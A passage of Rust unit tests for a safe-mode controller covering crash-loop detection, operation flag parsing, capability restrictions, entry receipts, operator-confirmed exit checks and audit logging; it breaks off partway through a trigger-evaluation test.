    fn admitted_safe_mode_scope_rejects_relative_or_parent_traversal_paths() {
        assert!(enforce_admitted_run_safe_mode(std::path::Path::new("app.js")).is_err());
        let directory = tempfile::tempdir().unwrap();
        let unresolved = directory.path().join("nested/../app.js");
        assert!(enforce_admitted_run_safe_mode(&unresolved).is_err());
    }

    fn crash_record(id: u128, entrypoint: &str, observed: u64) -> NativeCrashRecord {
        NativeCrashRecord {
            session_nonce: uuid::Uuid::from_u128(id).to_string(),
            entrypoint: entrypoint.to_string(),
            observed_at_epoch_secs: observed,
            cleanup_successful: true,
            evidence_capture_path: format!("/operator/captures/{id}.json"),
            retired: false,
        }
    }

    fn observe(
        controller: &mut SafeModeController,
        record: NativeCrashRecord,
        now: u64,
    ) -> CrashLoopObservation {
        controller
            .observe_native_crash(
                record,
                now,
                std::path::Path::new("/project/.franken-node/safe-mode/state.json"),
            )
            .unwrap()
    }

    #[test]
    fn native_crash_threshold_counts_one_entrypoint_and_includes_window_boundary() {
        let mut controller = SafeModeController::with_default_config();
        assert_eq!(
            observe(&mut controller, crash_record(1, "/project/a.js", 100), 100).crashes_in_window,
            1
        );
        assert_eq!(
            observe(&mut controller, crash_record(2, "/project/b.js", 125), 125).crashes_in_window,
            1
        );
        assert!(!controller.is_active());
        assert_eq!(
            observe(&mut controller, crash_record(3, "/project/a.js", 130), 130).crashes_in_window,
            2
        );
        let threshold = observe(&mut controller, crash_record(4, "/project/a.js", 160), 160);
        assert_eq!(threshold.crashes_in_window, 3);
        assert!(threshold.safe_mode_activated);
        assert_eq!(
            controller.entry_reason(),
            Some(&SafeModeEntryReason::CrashLoop {
                crash_count: 3,
                window_secs: 60,
            })
        );
        assert_eq!(
            controller.entry_receipt().unwrap().trust_state_hash,
            "degraded-no-hash"
        );
    }

    #[test]
    fn native_crash_reordered_delivery_and_expired_retries_do_not_recount() {
        let mut controller = SafeModeController::new(SafeModeConfig {
            crash_loop_threshold: 4,
            ..SafeModeConfig::default()
        });
        let first = crash_record(1, "/project/app.js", 200);
        observe(&mut controller, first.clone(), 210);
        let late = observe(
            &mut controller,
            crash_record(2, "/project/app.js", 195),
            211,
        );
        assert_eq!(late.crashes_in_window, 2);
        assert!(late.tracking_failure.is_none());
        let retry = observe(&mut controller, first.clone(), 212);
        assert_eq!(retry.crashes_in_window, 2);
        assert!(retry.duplicate);
        let fresh = observe(
            &mut controller,
            crash_record(3, "/project/app.js", 273),
            273,
        );
        assert_eq!(fresh.crashes_in_window, 1);
        let expired_retry = observe(&mut controller, first, 274);
        assert!(!expired_retry.counted);
        assert_eq!(expired_retry.crashes_in_window, 1);
        assert!(!expired_retry.safe_mode_active);
        assert_eq!(controller.native_crashes.len(), 1);
    }

    #[test]
    fn native_crash_recovery_retires_contributions_but_keeps_recent_nonce_identity() {
        let mut controller = SafeModeController::with_default_config();
        for id in 1..=3 {
            observe(
                &mut controller,
                crash_record(id, "/project/app.js", 1_000),
                1_000,
            );
        }
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        controller
            .exit_safe_mode(&verification, "operator", "1970-01-01T00:16:50Z")
            .unwrap();
        let retry = observe(
            &mut controller,
            crash_record(3, "/project/app.js", 1_000),
            1_011,
        );
        assert!(retry.duplicate);
        assert!(!retry.counted);
        assert_eq!(retry.crashes_in_window, 0);
        assert!(!retry.safe_mode_active);
        let fresh = observe(
            &mut controller,
            crash_record(4, "/project/app.js", 1_012),
            1_012,
        );
        assert_eq!(fresh.crashes_in_window, 1);
        assert!(!fresh.safe_mode_active);
        assert_eq!(controller.native_crashes.len(), 4);
    }

    fn assert_tracking_failure(controller: &SafeModeController, result: &CrashLoopObservation) {
        assert!(result.safe_mode_activated);
        assert!(result.tracking_failure.is_some());
        assert!(matches!(
            controller.entry_reason(),
            Some(SafeModeEntryReason::CrashTrackingFailure { .. })
        ));
        assert_eq!(
            controller.entry_receipt().unwrap().disposition,
            DegradedDisposition::FailClosed
        );
    }

    #[test]
    fn native_crash_clock_rollback_and_conflicting_identity_enter_safe_mode() {
        let mut clock = SafeModeController::with_default_config();
        observe(&mut clock, crash_record(1, "/project/app.js", 1_000), 1_000);
        let rollback = observe(&mut clock, crash_record(2, "/project/app.js", 999), 999);
        assert_tracking_failure(&clock, &rollback);
        assert_eq!(clock.native_crashes.len(), 1);

        let mut conflict = SafeModeController::with_default_config();
        let first = crash_record(1, "/project/app.js", 1_000);
        observe(&mut conflict, first.clone(), 1_000);
        let mut altered = first;
        altered.cleanup_successful = false;
        let conflicting = observe(&mut conflict, altered, 1_001);
        assert_tracking_failure(&conflict, &conflicting);
        assert_eq!(conflict.native_crashes.len(), 1);
        assert!(conflict.native_crashes[0].cleanup_successful);
    }

    #[test]
    fn native_crash_invalid_configuration_and_full_history_fail_closed_without_eviction() {
        let mut invalid = SafeModeController::new(SafeModeConfig {
            crash_loop_threshold: 0,
            ..SafeModeConfig::default()
        });
        let result = observe(
            &mut invalid,
            crash_record(1, "/project/app.js", 1_000),
            1_000,
        );
        assert_tracking_failure(&invalid, &result);

        let mut full = SafeModeController::with_default_config();
        full.native_crashes = (1..=MAX_NATIVE_CRASH_RECORDS)
            .map(|id| {
                let mut record = crash_record(id as u128, "/project/app.js", 1_000);
                record.retired = true;
                record
            })
            .collect();
        let first_nonce = full.native_crashes[0].session_nonce.clone();
        let result = observe(
            &mut full,
            crash_record(
                MAX_NATIVE_CRASH_RECORDS as u128 + 1,
                "/project/app.js",
                1_000,
            ),
            1_000,
        );
        assert_tracking_failure(&full, &result);
        assert_eq!(result.crashes_in_window, 0);
        assert_eq!(full.native_crashes.len(), MAX_NATIVE_CRASH_RECORDS);
        assert_eq!(full.native_crashes[0].session_nonce, first_nonce);
    }

    #[test]
    fn native_crash_fields_are_backward_compatible_with_existing_controllers() {
        let mut value = serde_json::to_value(SafeModeController::with_default_config()).unwrap();
        let object = value.as_object_mut().unwrap();
        object.remove("native_crashes");
        object.remove("last_native_crash_update_epoch_secs");
        let mut restored: SafeModeController = serde_json::from_value(value).unwrap();
        let result = observe(
            &mut restored,
            crash_record(1, "/project/app.js", 1_000),
            1_000,
        );
        assert_eq!(result.crashes_in_window, 1);
        assert_eq!(result.threshold, 3);
        assert_eq!(result.window_secs, 60);
        assert!(result.tracking_failure.is_none());
    }

    // -- OperationFlags tests -----------------------------------------------

    #[test]
    fn test_flags_none() {
        let flags = OperationFlags::none();
        assert!(!flags.safe_mode);
        assert!(!flags.degraded);
        assert!(!flags.read_only);
        assert!(!flags.no_network);
    }

    #[test]
    fn test_flags_safe_mode_only() {
        let flags = OperationFlags::safe_mode_only();
        assert!(flags.safe_mode);
        assert!(!flags.degraded);
        assert!(!flags.read_only);
        assert!(!flags.no_network);
    }

    #[test]
    fn test_flags_parse_empty() {
        let flags = OperationFlags::parse_args(&[]).expect("should succeed");
        assert_eq!(flags, OperationFlags::none());
    }

    #[test]
    fn test_flags_parse_safe_mode() {
        let flags = OperationFlags::parse_args(&["--safe-mode"]).expect("should succeed");
        assert!(flags.safe_mode);
    }

    #[test]
    fn test_flags_parse_degraded() {
        let flags = OperationFlags::parse_args(&["--degraded"]).expect("should succeed");
        assert!(flags.degraded);
    }

    #[test]
    fn test_flags_parse_read_only() {
        let flags = OperationFlags::parse_args(&["--read-only"]).expect("should succeed");
        assert!(flags.read_only);
    }

    #[test]
    fn test_flags_parse_no_network() {
        let flags = OperationFlags::parse_args(&["--no-network"]).expect("should succeed");
        assert!(flags.no_network);
    }

    #[test]
    fn test_flags_parse_all() {
        let flags = OperationFlags::parse_args(&[
            "--safe-mode",
            "--degraded",
            "--read-only",
            "--no-network",
        ])
        .unwrap();
        assert!(flags.safe_mode);
        assert!(flags.degraded);
        assert!(flags.read_only);
        assert!(flags.no_network);
    }

    #[test]
    fn test_flags_parse_unknown_flag() {
        let err = OperationFlags::parse_args(&["--unknown"]).unwrap_err();
        match err {
            SafeModeError::UnknownFlag {
                flag,
                recovery_hint,
            } => {
                assert_eq!(flag, "--unknown");
                assert!(recovery_hint.contains("Valid flags"));
            }
            _ => unreachable!("expected UnknownFlag error"),
        }
    }

    #[test]
    fn test_flags_parse_unknown_flag_in_sequence_reports_first_bad_flag() {
        let err =
            OperationFlags::parse_args(&["--read-only", "--bogus", "--safe-mode"]).unwrap_err();
        match err {
            SafeModeError::UnknownFlag {
                flag,
                recovery_hint,
            } => {
                assert_eq!(flag, "--bogus");
                assert!(recovery_hint.contains("--safe-mode"));
            }
            other => unreachable!("expected UnknownFlag error, got {other:?}"),
        }
    }

    #[test]
    fn test_flags_deterministic_parsing() {
        // INV-SMO-FLAGPARSE: same input => same output.
        let a =
            OperationFlags::parse_args(&["--safe-mode", "--read-only"]).expect("should succeed");
        let b =
            OperationFlags::parse_args(&["--safe-mode", "--read-only"]).expect("should succeed");
        assert_eq!(a, b);
    }

    #[test]
    fn test_flags_any_active() {
        assert!(!OperationFlags::none().any_active());
        assert!(OperationFlags::safe_mode_only().any_active());
    }

    #[test]
    fn test_flags_active_flag_names() {
        let flags = OperationFlags {
            safe_mode: true,
            degraded: false,
            read_only: true,
            no_network: false,
        };
        let names = flags.active_flag_names();
        assert_eq!(names, vec!["--safe-mode", "--read-only"]);
    }

    #[test]
    fn test_flags_detect_conflicts_safe_degraded() {
        let flags = OperationFlags {
            safe_mode: true,
            degraded: true,
            read_only: false,
            no_network: false,
        };
        let events = flags.detect_conflicts();
        assert_eq!(events.len(), 1);
        assert_eq!(events[0].code, SMO_003_FLAG_CONFLICT);
    }

    #[test]
    fn test_flags_detect_no_conflicts() {
        let flags = OperationFlags::safe_mode_only();
        let events = flags.detect_conflicts();
        assert!(events.is_empty());
    }

    #[test]
    fn test_flags_serde_roundtrip() {
        let flags = OperationFlags {
            safe_mode: true,
            degraded: false,
            read_only: true,
            no_network: true,
        };
        let json = serde_json::to_string(&flags).expect("serialize");
        let parsed: OperationFlags = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(flags, parsed);
    }

    #[test]
    fn test_flags_default() {
        let flags = OperationFlags::default();
        assert_eq!(flags, OperationFlags::none());
    }

    // -- Capability tests ---------------------------------------------------

    #[test]
    fn test_capability_all() {
        let caps = Capability::all();
        assert_eq!(caps.len(), 6);
    }

    #[test]
    fn test_capability_labels() {
        assert_eq!(Capability::ExtensionLoading.label(), "extension_loading");
        assert_eq!(Capability::TrustDelegations.label(), "trust_delegations");
        assert_eq!(Capability::TrustLedgerWrites.label(), "trust_ledger_writes");
        assert_eq!(Capability::OutboundNetwork.label(), "outbound_network");
        assert_eq!(Capability::ScheduledTasks.label(), "scheduled_tasks");
        assert_eq!(
            Capability::NonEssentialListeners.label(),
            "non_essential_listeners"
        );
    }

    #[test]
    fn test_capability_display() {
        assert_eq!(
            format!("{}", Capability::ExtensionLoading),
            "extension_loading"
        );
    }

    #[test]
    fn test_capability_serde_roundtrip() {
        let cap = Capability::ExtensionLoading;
        let json = serde_json::to_string(&cap).expect("serialize");
        let parsed: Capability = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(cap, parsed);
    }

    // -- SafeModeEntryReason tests ------------------------------------------

    #[test]
    fn test_entry_reason_display() {
        assert_eq!(
            format!("{}", SafeModeEntryReason::ExplicitFlag),
            "explicit_flag"
        );
        assert_eq!(
            format!("{}", SafeModeEntryReason::EnvironmentVariable),
            "environment_variable"
        );
        assert_eq!(
            format!("{}", SafeModeEntryReason::ConfigField),
            "config_field"
        );
        assert_eq!(
            format!("{}", SafeModeEntryReason::TrustCorruption),
            "trust_corruption"
        );
    }

    #[test]
    fn test_entry_reason_crash_loop_display() {
        let reason = SafeModeEntryReason::CrashLoop {
            crash_count: 5,
            window_secs: 60,
        };
        assert_eq!(format!("{reason}"), "crash_loop(5 in 60s)");
    }

    #[test]
    fn test_entry_reason_epoch_mismatch_display() {
        let reason = SafeModeEntryReason::EpochMismatch {
            local_epoch: 10,
            peer_epoch: 12,
        };
        assert_eq!(format!("{reason}"), "epoch_mismatch(local=10, peer=12)");
    }

    #[test]
    fn test_entry_reason_serde_roundtrip() {
        let reason = SafeModeEntryReason::CrashLoop {
            crash_count: 3,
            window_secs: 60,
        };
        let json = serde_json::to_string(&reason).expect("serialize");
        let parsed: SafeModeEntryReason = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(reason, parsed);
    }

    // -- SafeModeConfig tests -----------------------------------------------

    #[test]
    fn test_config_default() {
        let config = SafeModeConfig::default();
        assert!(!config.safe_mode);
        assert_eq!(config.crash_loop_threshold, 3);
        assert_eq!(config.crash_loop_window_secs, 60);
        assert!(config.check_env_var);
        assert_eq!(config.env_var_name, "FRANKEN_SAFE_MODE");
    }

    #[test]
    fn test_config_serde_roundtrip() {
        let config = SafeModeConfig::default();
        let json = serde_json::to_string(&config).expect("serialize");
        let parsed: SafeModeConfig = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(config, parsed);
    }

    // -- SafeModeEntryReceipt tests -----------------------------------------

    #[test]
    fn test_receipt_pass_when_no_inconsistencies() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        assert!(receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::Normal);
    }

    #[test]
    fn test_receipt_fail_when_inconsistencies() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::TrustCorruption,
            "sha256:abc",
            vec!["missing entry".to_string()],
            vec![AnomalyClassification::EvidenceIntegrityFailure {
                entry_index: 0,
                detail: "missing entry".to_string(),
            }],
        );
        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::FailClosed);
    }

    #[test]
    fn test_receipt_to_json() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        let json = receipt.to_json().expect("to_json should succeed");
        assert!(json.contains("sha256:abc"));
        assert!(json.contains("trust_proof_digest"));
    }

    #[test]
    fn test_receipt_serde_roundtrip() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        let json = serde_json::to_string(&receipt).expect("serialize");
        let parsed: SafeModeEntryReceipt = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(receipt, parsed);
    }

    // -- ExitVerification tests ---------------------------------------------

    #[test]
    fn test_exit_verification_all_passed() {
        let v = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        assert!(v.all_passed());
    }

    #[test]
    fn test_exit_verification_some_failed() {
        let v = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: false,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        assert!(!v.all_passed());
    }

    #[test]
    fn test_exit_verification_failed_checks() {
        let v = ExitVerification {
            trust_state_consistent: false,
            no_unresolved_incidents: false,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        let failed = v.failed_checks();
        assert_eq!(failed.len(), 2);
        assert!(failed.contains(&"trust_state_consistent".to_string()));
        assert!(failed.contains(&"no_unresolved_incidents".to_string()));
    }

    #[test]
    fn test_exit_verification_all_failed_checks_are_reported() {
        let v = ExitVerification {
            trust_state_consistent: false,
            no_unresolved_incidents: false,
            evidence_ledger_intact: false,
            operator_confirmed: false,
        };

        let failed = v.failed_checks();

        assert_eq!(failed.len(), 4);
        assert!(failed.contains(&"trust_state_consistent".to_string()));
        assert!(failed.contains(&"no_unresolved_incidents".to_string()));
        assert!(failed.contains(&"evidence_ledger_intact".to_string()));
        assert!(failed.contains(&"operator_confirmed".to_string()));
    }

    // -- SafeModeStatus tests -----------------------------------------------

    #[test]
    fn test_status_inactive() {
        let status = SafeModeStatus::inactive();
        assert!(!status.safe_mode_active);
        assert!(status.entry_reason.is_none());
    }

    #[test]
    fn test_status_to_json() {
        let status = SafeModeStatus::inactive();
        let json = status.to_json().expect("to_json should succeed");
        assert!(json.contains("safe_mode_active"));
    }

    #[test]
    fn test_status_serde_roundtrip() {
        let status = SafeModeStatus::inactive();
        let json = serde_json::to_string(&status).expect("serialize");
        let parsed: SafeModeStatus = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(status, parsed);
    }

    // -- SafeModeAction tests -----------------------------------------------

    #[test]
    fn test_action_display() {
        assert_eq!(format!("{}", SafeModeAction::Enter), "enter");
        assert_eq!(format!("{}", SafeModeAction::Exit), "exit");
        assert_eq!(
            format!("{}", SafeModeAction::CapabilityRestricted),
            "capability_restricted"
        );
        assert_eq!(format!("{}", SafeModeAction::ExitDenied), "exit_denied");
    }

    // -- SafeModeError tests ------------------------------------------------

    #[test]
    fn test_error_display_unknown_flag() {
        let err = SafeModeError::UnknownFlag {
            flag: "--bad".to_string(),
            recovery_hint: "use valid flags".to_string(),
        };
        let msg = format!("{err}");
        assert!(msg.contains("--bad"));
    }

    #[test]
    fn test_error_display_capability_restricted() {
        let err = SafeModeError::CapabilityRestricted {
            capability: Capability::ExtensionLoading,
            recovery_hint: "exit safe mode".to_string(),
        };
        let msg = format!("{err}");
        assert!(msg.contains("extension_loading"));
    }

    #[test]
    fn test_error_display_exit_precondition() {
        let err = SafeModeError::ExitPreconditionFailed {
            reason: "incidents unresolved".to_string(),
            recovery_hint: "resolve incidents".to_string(),
        };
        let msg = format!("{err}");
        assert!(msg.contains("incidents unresolved"));
    }

    #[test]
    fn test_error_display_trust_verification() {
        let err = SafeModeError::TrustVerificationFailed {
            inconsistencies: vec!["bad hash".to_string()],
            recovery_hint: "re-verify".to_string(),
        };
        let msg = format!("{err}");
        assert!(msg.contains("1 inconsistencies"));
    }

    #[test]
    fn test_error_serde_roundtrip() {
        let err = SafeModeError::UnknownFlag {
            flag: "--x".to_string(),
            recovery_hint: "fix".to_string(),
        };
        let json = serde_json::to_string(&err).expect("serialize");
        let parsed: SafeModeError = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(err, parsed);
    }

    // -- EventSeverity tests ------------------------------------------------

    #[test]
    fn test_severity_display() {
        assert_eq!(format!("{}", EventSeverity::Info), "INFO");
        assert_eq!(format!("{}", EventSeverity::Warn), "WARN");
        assert_eq!(format!("{}", EventSeverity::Error), "ERROR");
    }

    // -- Controller tests ---------------------------------------------------

    #[test]
    fn test_controller_new_inactive() {
        let ctrl = SafeModeController::with_default_config();
        assert!(!ctrl.is_active());
        assert!(ctrl.entry_reason().is_none());
    }

    #[test]
    fn test_controller_enter_safe_mode() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        assert!(ctrl.is_active());
        assert_eq!(
            ctrl.entry_reason(),
            Some(&SafeModeEntryReason::ExplicitFlag)
        );
    }

    #[test]
    fn test_controller_enter_emits_smo001() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        assert!(
            ctrl.events()
                .iter()
                .any(|e| e.code == SMO_001_SAFE_MODE_ACTIVATED)
        );
    }

    #[test]
    fn test_controller_enter_emits_smo002_for_each_capability() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let smo002_count = ctrl
            .events()
            .iter()
            .filter(|e| e.code == SMO_002_CAPABILITY_RESTRICTED)
            .count();
        assert_eq!(smo002_count, 6); // All 6 capabilities restricted.
    }

    #[test]
    fn test_controller_entry_receipt_created() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let receipt = ctrl.entry_receipt().expect("should have receipt");
        assert!(receipt.pass);
        assert_eq!(receipt.trust_state_hash, "sha256:test");
    }

    #[test]
    fn test_controller_entry_receipt_with_inconsistencies() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::TrustCorruption,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            vec!["hash mismatch".to_string()],
        );
        let receipt = ctrl.entry_receipt().expect("should have receipt");
        assert!(!receipt.pass);
        assert_eq!(receipt.inconsistencies.len(), 1);
    }

    #[test]
    fn test_controller_capability_restricted() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let result = ctrl.check_capability(&Capability::ExtensionLoading);
        assert!(result.is_err());
    }

    #[test]
    fn test_controller_capability_unrestricted_when_inactive() {
        let ctrl = SafeModeController::with_default_config();
        assert!(ctrl.check_capability(&Capability::ExtensionLoading).is_ok());
    }

    #[test]
    fn test_controller_exit_success() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        ctrl.exit_safe_mode(&verification, "operator-1", "2026-02-20T11:00:00Z")
            .expect("should succeed");
        assert!(!ctrl.is_active());
    }

    #[test]
    fn test_controller_exit_denied() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: false,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        let result = ctrl.exit_safe_mode(&verification, "operator-1", "2026-02-20T11:00:00Z");
        assert!(result.is_err());
        assert!(ctrl.is_active()); // Still active.
    }

    #[test]
    fn test_controller_exit_denied_preserves_restrictions_and_receipt() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: false,
            no_unresolved_incidents: false,
            evidence_ledger_intact: true,
            operator_confirmed: false,
        };

        let result = ctrl.exit_safe_mode(&verification, "operator-1", "2026-02-20T11:00:00Z");

        assert!(result.is_err());
        assert!(ctrl.is_active());
        assert!(ctrl.entry_receipt().is_some());
        assert!(
            ctrl.check_capability(&Capability::TrustLedgerWrites)
                .is_err()
        );
        assert!(
            !ctrl
                .events()
                .iter()
                .any(|event| event.code == SMO_005_SAFE_MODE_DEACTIVATED)
        );
        assert!(
            !ctrl
                .events()
                .iter()
                .any(|event| event.code == SMO_007_EXIT_CLEARANCE)
        );
    }

    #[test]
    fn test_controller_exit_emits_smo005() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };

        ctrl.exit_safe_mode(&verification, "operator-1", "2026-02-20T11:00:00Z")
            .expect("should succeed");

        assert!(ctrl.events().iter().any(
            |e| e.code == SMO_005_SAFE_MODE_DEACTIVATED && e.message == "Safe mode deactivated"
        ));
    }

    #[test]
    fn test_controller_exit_denied_audit_logged() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: false,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        let _ = ctrl.exit_safe_mode(&verification, "operator-1", "2026-02-20T11:00:00Z");
        let denied_entries: Vec<_> = ctrl
            .audit_log()
            .iter()
            .filter(|e| e.action == SafeModeAction::ExitDenied)
            .collect();
        assert_eq!(denied_entries.len(), 1);
    }

    #[test]
    fn test_controller_exit_requires_confirmation() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: false,
        };
        assert!(ctrl.exit_safe_mode(&verification, "op", "ts").is_err());
    }

    #[test]
    fn test_controller_suspended_capabilities() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let suspended = ctrl.suspended_capabilities();
        assert_eq!(suspended.len(), 6);
        assert!(suspended.contains(&"extension_loading".to_string()));
    }

    #[test]
    fn test_controller_status_when_active() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.set_flags(OperationFlags::safe_mode_only());
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let status = ctrl.status("2026-02-20T11:00:00Z");
        assert!(status.safe_mode_active);
        assert!(status.entry_reason.is_some());
        assert_eq!(status.suspended_capabilities.len(), 6);
    }

    #[test]
    fn test_controller_status_when_inactive() {
        let ctrl = SafeModeController::with_default_config();
        let status = ctrl.status("2026-02-20T10:00:00Z");
        assert!(!status.safe_mode_active);
    }

    #[test]
    fn test_controller_audit_log_on_enter() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        assert_eq!(ctrl.audit_log().len(), 1);
        assert_eq!(ctrl.audit_log()[0].action, SafeModeAction::Enter);
    }

    #[test]
    fn test_controller_audit_log_on_exit() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        ctrl.exit_safe_mode(&verification, "op", "ts")
            .expect("exit should succeed");
        let exit_entries: Vec<_> = ctrl
            .audit_log()
            .iter()
            .filter(|e| e.action == SafeModeAction::Exit)
            .collect();
        assert_eq!(exit_entries.len(), 1);
        assert_eq!(exit_entries[0].operator_id, Some("op".to_string()));
    }

    #[test]
    fn test_controller_set_flags_detects_conflicts() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.set_flags(OperationFlags {
            safe_mode: true,
            degraded: true,
            read_only: false,
            no_network: false,
        });
        assert!(
            ctrl.events()
                .iter()
                .any(|e| e.code == SMO_003_FLAG_CONFLICT)
        );
    }

    #[test]
    fn test_controller_take_events_drains() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(SafeModeEntryReason::ExplicitFlag, "ts", "hash", Vec::new());
        let events = ctrl.take_events();
        assert!(!events.is_empty());
        assert!(ctrl.events().is_empty());
    }

    #[test]
    fn test_controller_enter_degraded_state() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_degraded_state(
            SafeModeEntryReason::CrashLoop {
                crash_count: 5,
                window_secs: 60,
            },
            "2026-02-20T10:00:00Z",
        );
        assert!(ctrl.is_active());
        assert!(
            ctrl.events()
                .iter()
                .any(|e| e.code == SMO_004_DEGRADED_STATE_ENTERED)
        );
        let receipt = ctrl
            .entry_receipt()
            .expect("degraded entry should emit receipt");
        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::WidenUncertainty);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::CrashLoopDetected { .. }))
        );
    }

    // -- Trigger evaluation tests -------------------------------------------

    #[test]
    fn test_evaluate_triggers_explicit_flag() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::safe_mode_only();
        let reason = ctrl.evaluate_triggers(&flags, None, false);
        assert_eq!(reason, Some(SafeModeEntryReason::ExplicitFlag));
    }

    #[test]
    fn test_evaluate_triggers_env_var() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::none();
        let reason = ctrl.evaluate_triggers(&flags, Some("1"), false);
        assert_eq!(reason, Some(SafeModeEntryReason::EnvironmentVariable));
    }

    #[test]
    fn test_evaluate_triggers_env_var_true() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::none();
        let reason = ctrl.evaluate_triggers(&flags, Some("true"), false);
        assert_eq!(reason, Some(SafeModeEntryReason::EnvironmentVariable));
    }

    #[test]
    fn test_evaluate_triggers_env_var_false() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::none();
        let reason = ctrl.evaluate_triggers(&flags, Some("0"), false);
        assert!(reason.is_none());
    }

    #[test]
    fn test_evaluate_triggers_ignores_env_when_config_disables_env_check() {
        let ctrl = SafeModeController::new(SafeModeConfig {
            check_env_var: false,
            ..SafeModeConfig::default()
        });
        let flags = OperationFlags::none();

